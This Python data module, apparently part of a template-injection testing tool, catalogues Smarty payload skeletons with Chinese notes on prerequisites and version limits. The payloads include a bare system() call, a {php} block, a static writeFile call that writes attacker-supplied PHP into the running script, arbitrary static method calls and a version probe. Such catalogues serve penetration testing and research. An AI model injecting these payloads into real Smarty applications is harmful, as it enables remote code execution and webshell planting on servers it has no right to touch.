"""Smarty object-chain skeletons."""

from __future__ import annotations

from .base import chain

_SECURITY_NOTE = "enableSecurity() 的安全策略会限制裸 PHP 函数、静态方法与修饰符；版本与 allowed_* 列表需核对。"

CHAINS = (
    chain(
        id="smarty-bare-function",
        engine="smarty",
        name="Smarty 裸函数调用",
        category="rce",
        chain_skeleton="{system('{CMD}')}",
        entry_object="Smarty 模板表达式中的裸函数 system",
        steps=(
            "在 Smarty 标签中直接调用 system",
            "以 {CMD} 作为占位参数",
            "核对 Smarty 安全策略/disable_functions 是否允许该函数",
        ),
        engine_version="Smarty 3.x",
        prerequisites=("未启用或未拦截至裸函数的安全策略", "system 未被 disable_functions 禁用"),
        limitations=_SECURITY_NOTE + " 现代 Smarty 默认安全策略/托管环境可能禁用裸函数。",
        placeholder_names=("CMD",),
        risk_note="裸函数可用性取决于安全策略与 PHP disable_functions；system 高度敏感。",
    ),
    chain(
        id="smarty-php-block",
        engine="smarty",
        name="Smarty {php} 代码块",
        category="rce",
        chain_skeleton="{php}echo '{CMD}';{/php}",
        entry_object="{php} 块中的 PHP 代码",
        steps=(
            "使用 {php} 块直接书写 PHP 语句",
            "以 {CMD} 作为数据占位（非完整命令）",
            "核对 Smarty 版本与安全策略是否启用 {php}",
        ),
        engine_version="Smarty 3.1 前默认启用；3.1+ 默认禁用",
        prerequisites=("Smarty 版本允许 {php}", "安全策略未禁用 PHP 标签"),
        limitations="Smarty 3.1+ 默认禁用 {php}，且现代安全策略普遍拦截；旧版本也可能被 disable_functions/沙箱限制。",
        placeholder_names=("CMD",),
        risk_note="旧版本特性；现代 Smarty 通常不可用，需先确认版本与安全策略。",
    ),
    chain(
        id="smarty-static-writefile",
        engine="smarty",
        name="Smarty 静态方法写文件占位",
        category="static_call",
        chain_skeleton='{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"{PHP_CODE}",self::clearConfig())}',
        entry_object="Smarty_Internal_Write_File 静态方法",
        steps=(
            "调用 Smarty_Internal_Write_File::writeFile 静态方法",
            "第一参数为写入目标表达式占位（表中为 $SCRIPT_NAME 示例）",
            "第二参数 {PHP_CODE} 为用户提供的内容占位；第三参数为 clearConfig() 标志",
        ),
        engine_version="Smarty 3 / 4 / 5",
        prerequisites=("允许模板内静态方法调用", "目标写入路径可由模板表达式给出", "安全策略未禁用静态方法/写文件能力"),
        limitations="静态方法调用是核心原语但受 enableSecurity/allowed_php_functions/静态类白名单限制；$SCRIPT_NAME 与路径语义需按环境核对。",
        placeholder_names=("PHP_CODE",),
        risk_note="仅骨架；{PHP_CODE} 与写入目标均由用户自行替换，静态方法可用性取决于 Smarty 安全策略与版本。",
    ),
    chain(
        id="smarty-static-class",
        engine="smarty",
        name="Smarty 任意静态方法调用",
        category="static_call",
        chain_skeleton="{{CLASS}::{METHOD}({ARGS})}",
        entry_object="模板标签中的静态类方法 {CLASS}::{METHOD}",
        steps=(
            "在 Smarty 标签中书写 {CLASS}::{METHOD}({ARGS})",
            "占位符依次替换为实际类、方法与参数",
            "核对 Smarty 版本允许的静态调用与类加载",
        ),
        engine_version="Smarty 3.x / 4.x / 5.x",
        prerequisites=("静态方法调用未被安全策略禁用", "{CLASS} 已加载且方法为 public/static"),
        limitations="enableSecurity 会限制静态方法/类；自动加载、可见性与参数匹配决定是否可调用。",
        placeholder_names=("CLASS", "METHOD", "ARGS"),
        risk_note="任意静态方法仅在策略允许时可用；不提供类名/方法字典。",
    ),
    chain(
        id="smarty-version-probe",
        engine="smarty",
        name="Smarty 版本指纹",
        category="info_leak",
        chain_skeleton="{$smarty.version}",
        entry_object="$smarty",
        steps=(
            "输出 $smarty.version 观察 Smarty 版本",
            "与安全策略/已知修复版本对照",
        ),
        engine_version="Smarty 2.x / 3.x / 4.x / 5.x",
        prerequisites=("模板求值且 $smarty 变量可用", "输出未被完全转义或可观察差异"),
        limitations="仅版本线索；输出编码、缓存与过滤可能影响可读性。",
        placeholder_names=(),
        risk_note="确定性指纹但可能被白名单/输出过滤屏蔽；版本号不足以判定可利用性。",
    ),
    chain(
        id="smarty-sandbox-note",
        engine="smarty",
        name="Smarty 安全策略说明",
        category="sandbox_bypass",
        chain_skeleton="{* enableSecurity() 后裸函数和静态方法受 allowed_php_functions/allowed_modifiers/静态类策略限制；{php} 自 3.1 默认禁用；{literal}、nofilter 与修饰符白名单需一并核对 *}",
        entry_object="不适用（说明性条目）",
        steps=(
            "确认 Smarty 安全模式与 allowed_php_functions 列表",
            "确认 {php} 标签是否启用与 Smarty 版本",
            "确认静态方法白名单与修饰符策略",
        ),
        engine_version="Smarty 3.x / 4.x / 5.x",
        prerequisites=("已取得安全策略配置", "已确认 Smarty 版本"),
        limitations="说明性条目，不含载荷。",
        placeholder_names=(),
        risk_note="enableSecurity() 后裸函数和静态方法受策略限制；版本与 allowed_* 列表比单个标签更关键。",
    ),
)

__all__ = ["CHAINS"]
